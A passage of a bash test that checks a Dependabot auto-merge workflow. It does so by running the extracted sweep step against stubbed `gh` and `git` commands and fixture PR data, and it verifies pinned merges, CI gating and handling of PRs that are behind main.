# job `sweep` with no action to trust (structural), and the sweep's merge is gated
# on a check from OUTSIDE this workflow and pinned to the head that gate
# judged (behavioural — extracted from the real YAML and RUN, not read as
# text, for the same reason test_dependabot_sweep_list_failure above is run
# rather than grepped).
test_dependabot_sweep_merge_gating() {
    echo ""
    echo "=== Test: dependabot-auto-merge.yml (no premature merge; sweep gates on outside CI, pinned to head) ==="

    if ! command -v node >/dev/null 2>&1 || ! command -v jq >/dev/null 2>&1 || ! command -v bash >/dev/null 2>&1; then
        fail "auto-merge sweep gating: bash, jq and node must all be available — refusing to skip"
        return
    fi

    local wf="$REPO_ROOT/.github/workflows/dependabot-auto-merge.yml"

    # ── Structural: one job, no `uses:`, only the two dispatch triggers ───
    # The repo copy is the template, byte for byte: the sync overwrites any
    # drift, so a hand edit here that skips the template would be undone.
    local tmpl_wf="$REPO_ROOT/templates/dependabot-auto-merge/dependabot-auto-merge.yml"
    if cmp -s "$tmpl_wf" "$wf"; then
        pass "auto-merge: the repo copy is byte-identical to the template"
    else
        fail "auto-merge: $wf differs from $tmpl_wf — edit the template and copy it over the repo copy"
    fi
    local tmpl_sched="$REPO_ROOT/templates/dependabot-auto-merge/scheduler.d/dependabot-auto-merge.yml"
    local sched="$REPO_ROOT/.github/scheduler.d/dependabot-auto-merge.yml"
    if cmp -s "$tmpl_sched" "$sched"; then
        pass "auto-merge: the repo's schedule file is byte-identical to the template's"
    else
        fail "auto-merge: $sched differs from $tmpl_sched — edit the template and copy it over the repo copy"
    fi
    if node -e '
const fs = require("node:fs");
const YAML = require(process.argv[1] + "/node_modules/yaml");
const doc = YAML.parse(fs.readFileSync(process.argv[2], "utf8"));
const keys = Object.keys(doc || {});
const s = (doc["dependabot-auto-merge.yml"] || {}).schedules || [];
process.exit(keys.length === 1 && s.length === 1 && s[0].cron === "47 6 * * 2" ? 0 : 1);
' "$REPO_ROOT" "$tmpl_sched"; then
        pass "auto-merge: the template schedules only dependabot-auto-merge.yml, weekly on Tuesday at 06:47"
    else
        fail "auto-merge: $tmpl_sched should schedule only dependabot-auto-merge.yml, once, at 47 6 * * 2 (the weekly run; dependabot-sweep-fire.yml starts it on a day a Dependabot PR is open, ADR 0057)"
    fi
    local shape="$TEST_DIR/auto-merge-gating-shape.txt" shape_err="$TEST_DIR/auto-merge-gating-shape.err"
    if ! workflow_shape "$wf" > "$shape" 2> "$shape_err"; then
        fail "auto-merge: could not read the workflow's shape — $(head -1 "$shape_err")"
    else
        if [[ "$(grep '^job ' "$shape")" == "job sweep" ]]; then
            pass "auto-merge: the workflow has exactly one job, sweep"
        else
            fail "auto-merge: the workflow should have exactly one job, sweep — got [$(grep '^job ' "$shape" | tr '\n' ',')]; only the sweep merges (cms-platform#437)"
        fi
        # No `schedule`: the fleet's workflow scheduler dispatches it from
        # .github/scheduler.d/dependabot-auto-merge.yml, so GitHub's cron
        # would only start a second, late run of each slot.
        # repository_dispatch is how dependabot-sweep-fire.yml starts it on a
        # day a Dependabot PR is open (ADR 0057);
        # test/test-dependabot-sweep-fire.js pins the event type.
        if [[ "$(grep '^trigger ' "$shape" | sort | tr '\n' ',')" == "trigger repository_dispatch,trigger workflow_dispatch," ]]; then
            pass "auto-merge: the only triggers are workflow_dispatch and repository_dispatch"
        else
            fail "auto-merge: the only triggers should be workflow_dispatch and repository_dispatch — got [$(grep '^trigger ' "$shape" | tr '\n' ',')]"
        fi
    fi
    local uses_out="$TEST_DIR/auto-merge-gating-uses.txt"
    if node -e '
const fs = require("node:fs");
const YAML = require(process.argv[1] + "/node_modules/yaml");
const doc = YAML.parse(fs.readFileSync(process.argv[2], "utf8"));
let n = 0;
for (const spec of Object.values((doc && doc.jobs) || {})) {
  if (spec && "uses" in spec) console.log("job-level uses: " + spec.uses);
  for (const step of (spec && spec.steps) || []) {
    n++;
    if ("uses" in step) console.log("step uses: " + step.uses);
  }
}
console.log("steps " + n);
' "$REPO_ROOT" "$wf" > "$uses_out" 2>&1 && [[ "$(cat "$uses_out")" == "steps 1" ]]; then
        pass "auto-merge: no step uses an action (one run-only step)"
    else
        fail "auto-merge: the workflow must have one run-only step and no \`uses:\` — got [$(tr '\n' ',' < "$uses_out")]"
    fi

    # ── Behavioural: extract job sweep's "Sweep open Dependabot PRs" run body
    local body="$TEST_DIR/auto-merge-gating-sweep-body.sh"
    if ! workflow_run_body "$wf" 'app/dependabot' > "$body" 2>"$TEST_DIR/auto-merge-gating-extract.err"; then
        fail "auto-merge sweep gating: could not extract the sweep step — $(cat "$TEST_DIR/auto-merge-gating-extract.err")"
        return
    fi
    if grep -qF '${{' "$body"; then
        fail "auto-merge sweep gating: the step now interpolates \${{ }} — extract-and-run no longer models it"
        return
    fi
    if ! bash -n "$body" 2>"$TEST_DIR/auto-merge-gating-syntax.err"; then
        fail "auto-merge sweep gating: the extracted step is not valid bash — $(head -1 "$TEST_DIR/auto-merge-gating-syntax.err")"
        return
    fi

    local binhome="$TEST_DIR/auto-merge-gating-bin"
    mkdir -p "$binhome"
    # The sweep uses only gh and jq. This `git` exits 97 and logs, so a stray
    # call fails loudly, and the end of the test asserts nothing called it.
    cat > "$binhome/git" <<'GITSTUB'
#!/usr/bin/env bash
printf '%s\n' "$*" >> "$FIXTURES/git-called.log"
exit 97
GITSTUB
    chmod +x "$binhome/git"

    # `gh` stub: logs every call, serves `pr list`/`pr view` from FIXTURES,
    # fails `pr merge` only when its LAST arg (the PR number — kept last by
    # the workflow so `--match-head-commit <sha>` never gets mistaken for it)
    # is listed in MERGE_FAILS. `api .../pulls/N/files` serves
    # FIXTURES/files-N.json (an array of the API's file objects), else
    # FIXTURES/diff-files (one path per line), else one workflow file, and
    # applies the caller's own `--jq` filter with the real jq, so the filter
    # in the workflow is what is under test; FILES_FAIL=1 makes it fail like
    # an HTTP error. `api .../compare/...` answers FIXTURES/behind-by, else 0.
    # Any other `api` answers the way a real 404 does — body on stdout, exit
    # 1 — per AGENTS.md's "gh api ... --jq on an HTTP error" trap, so a caller
    # doing `x=$(gh api ...) || x=""` is exercised honestly. A `pr view
    # --json headRefOid` read is counted apart from the full reads: its first
    # answer is FIXTURES/recheck-head-N (the head as it is when the file list
    # has been read), later ones pr-N.after.json. Anything unmodeled exits 90,
    # loud rather than a silent 0/1 that could be mistaken for a modeled
    # outcome.
    cat > "$binhome/gh" <<'GHSTUB'
#!/usr/bin/env bash
printf '%s\n' "$*" >> "$FIXTURES/calls.log"
case "${1:-}" in
    pr)
        case "${2:-}" in
            list)
                cat "$FIXTURES/pr-numbers.txt"
                exit 0
                ;;
            view)
                num="$3"
                if [[ "$*" == *"--json headRefOid" ]]; then
                    hc="$FIXTURES/headview-count-${num}"
                    hn=0
                    [[ -f "$hc" ]] && hn=$(cat "$hc")
                    hn=$((hn + 1))
                    echo "$hn" > "$hc"
                    if [[ "$hn" -eq 1 && -f "$FIXTURES/recheck-head-${num}" ]]; then
                        printf '{"headRefOid":"%s"}\n' "$(cat "$FIXTURES/recheck-head-${num}")"
                    elif [[ "$hn" -gt 1 && -f "$FIXTURES/pr-${num}.after.json" ]]; then
                        jq -c '{headRefOid}' "$FIXTURES/pr-${num}.after.json"
                    else
                        jq -c '{headRefOid}' "$FIXTURES/pr-${num}.json"
                    fi
                    exit 0
                fi
                counter="$FIXTURES/view-count-${num}"
                n=0
                [[ -f "$counter" ]] && n=$(cat "$counter")
                n=$((n + 1))
                echo "$n" > "$counter"
                if [[ "$n" -gt 1 && -f "$FIXTURES/pr-${num}.after.json" ]]; then
                    cat "$FIXTURES/pr-${num}.after.json"
                else
                    cat "$FIXTURES/pr-${num}.json"
                fi
                exit 0
                ;;
            merge)
                last="${*: -1}"
                case " ${MERGE_FAILS:-} " in
                    *" ${last} "*)
                        echo "mock gh: merge refused for #${last}" >&2
                        exit 1
                        ;;
                    *) exit 0 ;;
                esac
                ;;
            *)
                echo "mock gh: unexpected pr subcommand: $*" >&2
                exit 1
                ;;
        esac
        ;;
    api)
        endpoint=""
        jqf=""
        shift
        while [[ $# -gt 0 ]]; do
            case "$1" in
                --paginate) ;;
                --jq) jqf="$2"; shift ;;
                *) endpoint="$1" ;;
            esac
            shift
        done
        case "$endpoint" in
            repos/*/pulls/*/files\?per_page=100)
                if [[ -n "${FILES_FAIL:-}" ]]; then
                    echo '{"message":"Server Error"}'
                    exit 1
                fi
                num="${endpoint#*/pulls/}"
                num="${num%%/*}"
                if [[ -f "$FIXTURES/files-${num}.json" ]]; then
                    src="$FIXTURES/files-${num}.json"
                elif [[ -f "$FIXTURES/diff-files" ]]; then
                    src="$FIXTURES/files-from-diff.json"
                    jq -Rn '[inputs | {filename: ., status: "modified", patch: "@@ -1 +1 @@\n-      - uses: a/b@v1\n+      - uses: a/b@v2 # v2"}]' < "$FIXTURES/diff-files" > "$src"
                else
                    src="$FIXTURES/files-default.json"
                    echo '[{"filename":".github/workflows/ci.yml","status":"modified","patch":"@@ -1 +1 @@\n-      - uses: a/b@v1\n+      - uses: a/b@v2 # v2"}]' > "$src"
                fi
                jq -r "$jqf" "$src"
                exit 0
                ;;
            repos/*/pulls/*/commits\?per_page=100)
                if [[ -n "${COMMITS_FAIL:-}" ]]; then
                    echo '{"message":"Server Error"}'
                    exit 1
                fi
                num="${endpoint#*/pulls/}"
                num="${num%%/*}"
                if [[ -f "$FIXTURES/commits-${num}.json" ]]; then
                    src="$FIXTURES/commits-${num}.json"
                else
                    src="$FIXTURES/commits-default.json"
                    echo '[{"sha":"1111111111111111111111111111111111111111","author":{"login":"dependabot[bot]","id":49699333},"committer":{"login":"web-flow","id":19864447},"commit":{"committer":{"email":"noreply@github.com"},"verification":{"verified":true,"reason":"valid"}},"parents":[{}]}]' > "$src"
                fi
                jq -r "$jqf" "$src"
                exit 0
                ;;
            repos/*/issues/*/comments\?per_page=100)
                if [[ -n "${COMMENTS_FAIL:-}" ]]; then
                    echo '{"message":"Server Error"}'
                    exit 1
                fi
                num="${endpoint#*/issues/}"
                num="${num%%/*}"
                if [[ -f "$FIXTURES/comments-${num}.json" ]]; then
                    src="$FIXTURES/comments-${num}.json"
                else
                    src="$FIXTURES/comments-default.json"
                    echo '[]' > "$src"
                fi
                jq -r "$jqf" "$src"
                exit 0
                ;;
            repos/*/compare/*)
                if [[ -f "$FIXTURES/compare-fails" ]]; then
                    echo '{"message":"Not Found"}'
                    exit 1
                fi
                if [[ -f "$FIXTURES/behind-by" ]]; then cat "$FIXTURES/behind-by"; else echo 0; fi
                exit 0
                ;;
            *)
                echo '{"message":"Not Found"}'
                exit 1
                ;;
        esac
        ;;
    *)
        exit 90
        ;;
esac
GHSTUB
    chmod +x "$binhome/gh"

    # `sleep` stub: read_pr's UNKNOWN re-reads wait 10s each for real.
    printf '#!/usr/bin/env bash\nexit 0\n' > "$binhome/sleep"
    chmod +x "$binhome/sleep"

    # write_pr <output-file> <num> <head-sha> <mergeable> <merge-state> <rollup-json> [changed-files, default 1]
    write_pr() {
        local file="$1" num="$2" head="$3" mergeable="$4" mstate="$5" rollup="$6" changed="${7:-1}"
        printf '{"number":%s,"baseRefName":"main","headRefOid":"%s","mergeable":"%s","mergeStateStatus":"%s","statusCheckRollup":%s,"changedFiles":%s}\n' \
            "$num" "$head" "$mergeable" "$mstate" "$rollup" "$changed" > "$file"
    }

    # run_case <fixtures-dir> <merge-fails> <self-workflow> <out-file> — runs
    # the extracted step against that fixture set and prints the exit code.
    run_case() {
        local fx="$1" mf="$2" sw="$3" out="$4" rc=0
        PATH="$binhome:$PATH" FIXTURES="$fx" MERGE_FAILS="$mf" SWEEP_TEST="${SWEEP_TEST:-}" SWEEP_NOW_EPOCH="${SWEEP_NOW_EPOCH:-}" \
            FILES_FAIL="${FILES_FAIL:-}" COMMITS_FAIL="${COMMITS_FAIL:-}" COMMENTS_FAIL="${COMMENTS_FAIL:-}" \
            GITHUB_REPOSITORY="Adam-S-Daniel/_agent-guidance" SELF_WORKFLOW="$sw" \
            bash "$body" > "$out" 2>&1 || rc=$?
        echo "$rc"
    }

    local HEAD_X="aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
    local HEAD_Y="bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb"
    local SELF="Dependabot auto-merge"

    # (a) CI `test` SUCCESS + this workflow's own `auto-merge` SUCCESS — the
    #     merge fires exactly once, pinned to the head these checks judged.
    local fx_a="$TEST_DIR/auto-merge-gating-case-a"
    mkdir -p "$fx_a"
    printf '900\n' > "$fx_a/pr-numbers.txt"
    write_pr "$fx_a/pr-900.json" 900 "$HEAD_X" "MERGEABLE" "CLEAN" \
        '[{"workflowName":"CI","name":"test","conclusion":"SUCCESS"},{"workflowName":"Dependabot auto-merge","name":"auto-merge","conclusion":"SUCCESS"}]'
    local out_a="$TEST_DIR/auto-merge-gating-out-a.txt" rc_a
    rc_a=$(run_case "$fx_a" "" "$SELF" "$out_a")
    if [[ "$rc_a" -eq 0 ]]; then
        pass "sweep gating (a): CI green + own-workflow green exits 0"
    else
        fail "sweep gating (a): CI green + own-workflow green exits 0 — got $rc_a: $(cat "$out_a")"
    fi
    local merges_a
    merges_a=$(grep -c '^pr merge ' "$fx_a/calls.log" 2>/dev/null || true)
    if [[ "$merges_a" == "1" ]]; then
        pass "sweep gating (a): exactly one pr merge call"
    else
        fail "sweep gating (a): exactly one pr merge call — got ${merges_a:-0}: $(cat "$fx_a/calls.log" 2>/dev/null)"
    fi
    assert_contains "$fx_a/calls.log" "--match-head-commit $HEAD_X" \
        "sweep gating (a): the merge is pinned with --match-head-commit <head-sha>"
    if grep -qE -- "--match-head-commit $HEAD_X 900\$" "$fx_a/calls.log" 2>/dev/null; then
        pass "sweep gating (a): the merge call ends with the PR number"
    else
        fail "sweep gating (a): the merge call should end with the PR number — got: $(cat "$fx_a/calls.log" 2>/dev/null)"
    fi
    assert_contains "$out_a" "merged=1 waiting=0 skipped=0 blocked=0 failed=0" \
        "sweep gating (a): summary is merged=1 waiting=0 skipped=0 blocked=0 failed=0"

    # (b) every check on the head is from THIS workflow — no real CI has
    #     reported, so the floor must not be satisfied by the gate itself.
    local fx_b="$TEST_DIR/auto-merge-gating-case-b"
    mkdir -p "$fx_b"
    printf '900\n' > "$fx_b/pr-numbers.txt"
    write_pr "$fx_b/pr-900.json" 900 "$HEAD_X" "MERGEABLE" "CLEAN" \
        '[{"workflowName":"Dependabot auto-merge","name":"auto-merge","conclusion":"SUCCESS"}]'
    local out_b="$TEST_DIR/auto-merge-gating-out-b.txt" rc_b
    rc_b=$(run_case "$fx_b" "" "$SELF" "$out_b")
    if [[ ! -f "$fx_b/calls.log" ]] || ! grep -qF -- 'pr merge' "$fx_b/calls.log"; then
        pass "sweep gating (b): no pr merge call when every check is this workflow's own"
    else
        fail "sweep gating (b): no pr merge call when every check is this workflow's own — got: $(cat "$fx_b/calls.log")"
    fi
    assert_contains "$out_b" "no check from outside this workflow" \
        "sweep gating (b): it says why it skipped"
    assert_contains "$out_b" "skipped=1" \
        "sweep gating (b): summary counts it as skipped"

    # (c) CI has reported but not yet concluded (`conclusion: null`) — no
    #     merge, same as any other not-yet-green check.
    local fx_c="$TEST_DIR/auto-merge-gating-case-c"
    mkdir -p "$fx_c"
    printf '900\n' > "$fx_c/pr-numbers.txt"
    write_pr "$fx_c/pr-900.json" 900 "$HEAD_X" "MERGEABLE" "CLEAN" \
        '[{"workflowName":"CI","name":"test","conclusion":null},{"workflowName":"Dependabot auto-merge","name":"auto-merge","conclusion":"SUCCESS"}]'
    local out_c="$TEST_DIR/auto-merge-gating-out-c.txt"
    run_case "$fx_c" "" "$SELF" "$out_c" >/dev/null
    if [[ ! -f "$fx_c/calls.log" ]] || ! grep -qF -- 'pr merge' "$fx_c/calls.log"; then
        pass "sweep gating (c): no pr merge call while CI's conclusion is still null"
    else
        fail "sweep gating (c): no pr merge call while CI's conclusion is still null — got: $(cat "$fx_c/calls.log")"
    fi

    # (d) the pinned merge is refused and the head has since moved — do not
    #     treat it as behind; the next sweep judges the new head.
    local fx_d="$TEST_DIR/auto-merge-gating-case-d"
    mkdir -p "$fx_d"
    printf '900\n' > "$fx_d/pr-numbers.txt"
    write_pr "$fx_d/pr-900.json" 900 "$HEAD_X" "MERGEABLE" "CLEAN" \
        '[{"workflowName":"CI","name":"test","conclusion":"SUCCESS"},{"workflowName":"Dependabot auto-merge","name":"auto-merge","conclusion":"SUCCESS"}]'
    write_pr "$fx_d/pr-900.after.json" 900 "$HEAD_Y" "MERGEABLE" "CLEAN" \
        '[{"workflowName":"CI","name":"test","conclusion":"SUCCESS"},{"workflowName":"Dependabot auto-merge","name":"auto-merge","conclusion":"SUCCESS"}]'
    local out_d="$TEST_DIR/auto-merge-gating-out-d.txt" rc_d
    rc_d=$(run_case "$fx_d" "900" "$SELF" "$out_d")
    if [[ "$rc_d" -eq 0 ]]; then
        pass "sweep gating (d): a refused merge with a moved head still exits 0"
    else
        fail "sweep gating (d): a refused merge with a moved head still exits 0 — got $rc_d: $(cat "$out_d")"
    fi
    assert_not_contains "$fx_d/calls.log" "update-branch" \
        "sweep gating (d): never calls pr update-branch"
    assert_not_contains "$fx_d/calls.log" "pr comment" \
        "sweep gating (d): never comments"
    assert_contains "$out_d" "its head moved" \
        "sweep gating (d): it says the head moved"
    assert_contains "$out_d" "skipped=1" \
        "sweep gating (d): summary counts it as skipped, not updated"

    # (e) SELF_WORKFLOW is empty — the sweep cannot tell its own checks from
    #     real CI, so it must refuse outright rather than merge blind.
    local out_e="$TEST_DIR/auto-merge-gating-out-e.txt" rc_e
    rc_e=$(run_case "$fx_a" "" "" "$out_e")
    if [[ "$rc_e" -ne 0 ]]; then
        pass "sweep gating (e): an empty SELF_WORKFLOW exits non-zero"
    else
        fail "sweep gating (e): an empty SELF_WORKFLOW exits non-zero — got 0: $(cat "$out_e")"
    fi
    assert_contains "$out_e" "SELF_WORKFLOW is empty" \
        "sweep gating (e): it says why"

    # (f) headRefOid is not a 40-hex sha — refuse rather than merge unpinned.
    local fx_f="$TEST_DIR/auto-merge-gating-case-f"
    mkdir -p "$fx_f"
    printf '900\n' > "$fx_f/pr-numbers.txt"
    write_pr "$fx_f/pr-900.json" 900 "abc" "MERGEABLE" "CLEAN" \
        '[{"workflowName":"CI","name":"test","conclusion":"SUCCESS"},{"workflowName":"Dependabot auto-merge","name":"auto-merge","conclusion":"SUCCESS"}]'
    local out_f="$TEST_DIR/auto-merge-gating-out-f.txt"
    run_case "$fx_f" "" "$SELF" "$out_f" >/dev/null
    if [[ ! -f "$fx_f/calls.log" ]] || ! grep -qF -- 'pr merge' "$fx_f/calls.log"; then
        pass "sweep gating (f): no pr merge call when headRefOid is not a 40-hex sha"
    else
        fail "sweep gating (f): no pr merge call when headRefOid is not a 40-hex sha — got: $(cat "$fx_f/calls.log")"
    fi

    # (g) the pinned merge is refused, the head has NOT moved, and the PR is
    #     BEHIND — it waits for Dependabot's rebase rather than retry the merge.
    local fx_g="$TEST_DIR/auto-merge-gating-case-g"
    mkdir -p "$fx_g"
    printf '900\n' > "$fx_g/pr-numbers.txt"
    write_pr "$fx_g/pr-900.json" 900 "$HEAD_X" "MERGEABLE" "BEHIND" \
        '[{"workflowName":"CI","name":"test","conclusion":"SUCCESS"},{"workflowName":"Dependabot auto-merge","name":"auto-merge","conclusion":"SUCCESS"}]'
    local out_g="$TEST_DIR/auto-merge-gating-out-g.txt" rc_g
    rc_g=$(run_case "$fx_g" "900" "$SELF" "$out_g")
    if [[ "$rc_g" -eq 0 ]]; then
        pass "sweep gating (g): a refused BEHIND merge with an unmoved head still exits 0"
    else
        fail "sweep gating (g): a refused BEHIND merge with an unmoved head still exits 0 — got $rc_g: $(cat "$out_g")"
    fi
    assert_not_contains "$fx_g/calls.log" "pr comment" \
        "sweep gating (g): the sweep never comments"
    assert_not_contains "$fx_g/calls.log" "update-branch" \
        "sweep gating (g): never pushes to the Dependabot branch"
    assert_contains "$out_g" "waiting=1" \
        "sweep gating (g): summary counts it as waiting"

    # (h) #296 on 2026-10-20: the merge is refused and mergeStateStatus is
    #     CLEAN (main does not require an up-to-date head), but the head is
    #     2 commits behind main. Treat it as stale and wait for Dependabot,
    #     rather than report "not behind".
    local fx_h="$TEST_DIR/auto-merge-gating-case-h"
    mkdir -p "$fx_h"
    printf '900\n' > "$fx_h/pr-numbers.txt"
    printf '2\n' > "$fx_h/behind-by"
    write_pr "$fx_h/pr-900.json" 900 "$HEAD_X" "MERGEABLE" "CLEAN" \
        '[{"workflowName":"CI","name":"test","conclusion":"SUCCESS"},{"workflowName":"Dependabot auto-merge","name":"auto-merge","conclusion":"SUCCESS"}]'
    local out_h="$TEST_DIR/auto-merge-gating-out-h.txt" rc_h
    rc_h=$(run_case "$fx_h" "900" "$SELF" "$out_h")
    if [[ "$rc_h" -eq 0 ]]; then
        pass "sweep gating (h): a refused CLEAN merge that is behind by commit count exits 0"
    else
        fail "sweep gating (h): a refused CLEAN merge that is behind by commit count exits 0 — got $rc_h: $(cat "$out_h")"
    fi
    assert_not_contains "$fx_h/calls.log" "pr comment" \
        "sweep gating (h): the sweep never comments"
    assert_not_contains "$fx_h/calls.log" "update-branch" \
        "sweep gating (h): never pushes to the Dependabot branch"
    assert_not_contains "$out_h" "is not behind" \
        "sweep gating (h): does not claim the PR is not behind"
    assert_contains "$out_h" "waiting=1" \
        "sweep gating (h): summary counts it as waiting"

    # (i) a PR behind its base with the owner's rebase request for THIS head
    #     (a non-bot comment: first line @dependabot rebase, then the marker):
    #     25 h old is BLOCKED (the run goes red), 23 h old is still WAITING.
    #     "Now" is the SWEEP_NOW_EPOCH test seam, honored only with SWEEP_TEST=1.
    local NOW_EPOCH=1800000000 req_iso
    iso_ago() { date -u -d "@$((NOW_EPOCH - $1 * 3600))" +%Y-%m-%dT%H:%M:%SZ; }
    local fx_i out_i rc_i
    for hrs in 25 23; do
        fx_i="$TEST_DIR/auto-merge-gating-case-i$hrs"
        mkdir -p "$fx_i"
        printf '900\n' > "$fx_i/pr-numbers.txt"
        printf '2\n' > "$fx_i/behind-by"
        req_iso=$(iso_ago "$hrs")
        printf '[{"user":{"login":"some-owner","type":"User"},"author_association":"OWNER","created_at":"%s","body":"@dependabot rebase\\r\\n\\r\\n<!-- fleet-worker: behind at %s -->\\n\\nfooter"}]\n' \
            "$req_iso" "$HEAD_X" > "$fx_i/comments-900.json"
        write_pr "$fx_i/pr-900.json" 900 "$HEAD_X" "MERGEABLE" "CLEAN" \
            '[{"workflowName":"CI","name":"test","conclusion":"SUCCESS"},{"workflowName":"Dependabot auto-merge","name":"auto-merge","conclusion":"SUCCESS"}]'
        out_i="$TEST_DIR/auto-merge-gating-out-i$hrs.txt"
        rc_i=$(SWEEP_TEST=1 SWEEP_NOW_EPOCH=$NOW_EPOCH run_case "$fx_i" "" "$SELF" "$out_i")
        assert_not_contains "$fx_i/calls.log" "pr merge" "sweep gating (i$hrs): a behind PR is never merged"
        if [[ "$hrs" == 25 ]]; then
            if [[ "$rc_i" -ne 0 ]]; then pass "sweep gating (i25): a rebase request over 24 h old exits non-zero"; else fail "sweep gating (i25): a rebase request over 24 h old exits non-zero — got 0: $(cat "$out_i")"; fi
            assert_contains "$out_i" "blocked=1" "sweep gating (i25): counted as blocked"
            assert_contains "$out_i" "Dependabot has not rebased it" "sweep gating (i25): the error says Dependabot has not rebased it"
            assert_not_contains "$out_i" "blocked by the base branch policy" "sweep gating (i25): the policy summary does not claim a policy cause"
        else
            if [[ "$rc_i" -eq 0 ]]; then pass "sweep gating (i23): a rebase request under 24 h old exits 0"; else fail "sweep gating (i23): a rebase request under 24 h old exits 0 — got $rc_i: $(cat "$out_i")"; fi
            assert_contains "$out_i" "waiting=1" "sweep gating (i23): still waiting"
            assert_contains "$out_i" "blocked=0" "sweep gating (i23): not blocked"
        fi
    done
    # The seam is ignored without SWEEP_TEST=1: a request dated 2100 is not
    # 24 h old by the real clock, though the seam would say it is.
    fx_i="$TEST_DIR/auto-merge-gating-case-inoseam"
    mkdir -p "$fx_i"
    printf '900\n' > "$fx_i/pr-numbers.txt"
    printf '2\n' > "$fx_i/behind-by"
    printf '[{"user":{"login":"some-owner","type":"User"},"author_association":"OWNER","created_at":"2100-01-01T00:00:00Z","body":"@dependabot rebase\\n\\n<!-- fleet-worker: behind at %s -->"}]\n' "$HEAD_X" > "$fx_i/comments-900.json"
    write_pr "$fx_i/pr-900.json" 900 "$HEAD_X" "MERGEABLE" "CLEAN" \
        '[{"workflowName":"CI","name":"test","conclusion":"SUCCESS"},{"workflowName":"Dependabot auto-merge","name":"auto-merge","conclusion":"SUCCESS"}]'
    out_i="$TEST_DIR/auto-merge-gating-out-inoseam.txt"
    rc_i=$(SWEEP_NOW_EPOCH=5000000000 run_case "$fx_i" "" "$SELF" "$out_i")
    assert_contains "$out_i" "waiting=1" "sweep gating (i): SWEEP_NOW_EPOCH is ignored unless SWEEP_TEST=1"

    # (j) control: refused, CLEAN and NOT behind — still the "not behind"
    #     error, and no refresh attempt.
    local fx_j="$TEST_DIR/auto-merge-gating-case-j"
    mkdir -p "$fx_j"
    printf '900\n' > "$fx_j/pr-numbers.txt"
    write_pr "$fx_j/pr-900.json" 900 "$HEAD_X" "MERGEABLE" "CLEAN" \
        '[{"workflowName":"CI","name":"test","conclusion":"SUCCESS"},{"workflowName":"Dependabot auto-merge","name":"auto-merge","conclusion":"SUCCESS"}]'
    local out_j="$TEST_DIR/auto-merge-gating-out-j.txt"
    run_case "$fx_j" "900" "$SELF" "$out_j" >/dev/null
    assert_not_contains "$fx_j/calls.log" "pr comment" \
        "sweep gating (j): no rebase request when the head is not behind"
    assert_contains "$out_j" "is not behind main" \
        "sweep gating (j): reports the merge refusal as not behind"

    # (k) #296 on 2026-10-29: the first read after main moved answers
    #     mergeable=UNKNOWN. The sweep re-reads instead of skipping, and
    #     merges once GitHub has computed MERGEABLE.
    local fx_k="$TEST_DIR/auto-merge-gating-case-k"
    mkdir -p "$fx_k"
    printf '900\n' > "$fx_k/pr-numbers.txt"
    write_pr "$fx_k/pr-900.json" 900 "$HEAD_X" "UNKNOWN" "UNKNOWN" \
        '[{"workflowName":"CI","name":"test","conclusion":"SUCCESS"},{"workflowName":"Dependabot auto-merge","name":"auto-merge","conclusion":"SUCCESS"}]'
    write_pr "$fx_k/pr-900.after.json" 900 "$HEAD_X" "MERGEABLE" "CLEAN" \
        '[{"workflowName":"CI","name":"test","conclusion":"SUCCESS"},{"workflowName":"Dependabot auto-merge","name":"auto-merge","conclusion":"SUCCESS"}]'
    local out_k="$TEST_DIR/auto-merge-gating-out-k.txt"
    run_case "$fx_k" "" "$SELF" "$out_k" >/dev/null
    assert_contains "$out_k" "merged=1 waiting=0 skipped=0 blocked=0 failed=0" \
        "sweep gating (k): a first-read UNKNOWN is re-read and then merged"

    # (l) control: UNKNOWN on every read stops after the bound and skips,
    #     saying how many re-reads it made.
    local fx_l="$TEST_DIR/auto-merge-gating-case-l"
    mkdir -p "$fx_l"
    printf '900\n' > "$fx_l/pr-numbers.txt"
    write_pr "$fx_l/pr-900.json" 900 "$HEAD_X" "UNKNOWN" "UNKNOWN" \
        '[{"workflowName":"CI","name":"test","conclusion":"SUCCESS"}]'
    local out_l="$TEST_DIR/auto-merge-gating-out-l.txt"
    run_case "$fx_l" "" "$SELF" "$out_l" >/dev/null
    assert_contains "$out_l" "still UNKNOWN after 6 re-reads" \
        "sweep gating (l): an UNKNOWN that never resolves is skipped after 6 re-reads"
    assert_not_contains "$fx_l/calls.log" "pr merge" \
        "sweep gating (l): no pr merge call while mergeable stays UNKNOWN"

    # (m) #296 on 2026-10-27: Dependabot rewrites actions.lock with every
    #     action bump (ADR 0024). The re-check accepts it beside workflow YAML.
    local fx_m="$TEST_DIR/auto-merge-gating-case-m"
    mkdir -p "$fx_m"
    printf '900\n' > "$fx_m/pr-numbers.txt"
    printf '.github/workflows/actions.lock\n.github/workflows/ci.yml\n' > "$fx_m/diff-files"
    write_pr "$fx_m/pr-900.json" 900 "$HEAD_X" "MERGEABLE" "CLEAN" \
        '[{"workflowName":"CI","name":"test","conclusion":"SUCCESS"},{"workflowName":"Dependabot auto-merge","name":"auto-merge","conclusion":"SUCCESS"}]' 2
    local out_m="$TEST_DIR/auto-merge-gating-out-m.txt"
    run_case "$fx_m" "" "$SELF" "$out_m" >/dev/null
    assert_contains "$out_m" "merged=1" \
        "sweep gating (m): a diff of workflow YAML plus actions.lock merges"

    # (n) control: any other non-manifest path is still left for a human.
    local fx_n="$TEST_DIR/auto-merge-gating-case-n"
    mkdir -p "$fx_n"
    printf '900\n' > "$fx_n/pr-numbers.txt"
    printf '.github/workflows/actions.lock\nscripts/sync.sh\n' > "$fx_n/diff-files"
    write_pr "$fx_n/pr-900.json" 900 "$HEAD_X" "MERGEABLE" "CLEAN" \
        '[{"workflowName":"CI","name":"test","conclusion":"SUCCESS"},{"workflowName":"Dependabot auto-merge","name":"auto-merge","conclusion":"SUCCESS"}]' 2
    local out_n="$TEST_DIR/auto-merge-gating-out-n.txt"
    run_case "$fx_n" "" "$SELF" "$out_n" >/dev/null
    assert_not_contains "$fx_n/calls.log" "pr merge" \
        "sweep gating (n): no pr merge call when the diff touches a non-manifest path"

    local cs_ok='[{"workflowName":"CI","name":"test","conclusion":"SUCCESS"}]'

    # (o) the files API fails — the diff cannot be read, so the PR is skipped,
    #     never merged.
    local fx_o="$TEST_DIR/auto-merge-gating-case-o"
    mkdir -p "$fx_o"
    printf '900\n' > "$fx_o/pr-numbers.txt"
    write_pr "$fx_o/pr-900.json" 900 "$HEAD_X" "MERGEABLE" "CLEAN" "$cs_ok"
    local out_o="$TEST_DIR/auto-merge-gating-out-o.txt" rc_o
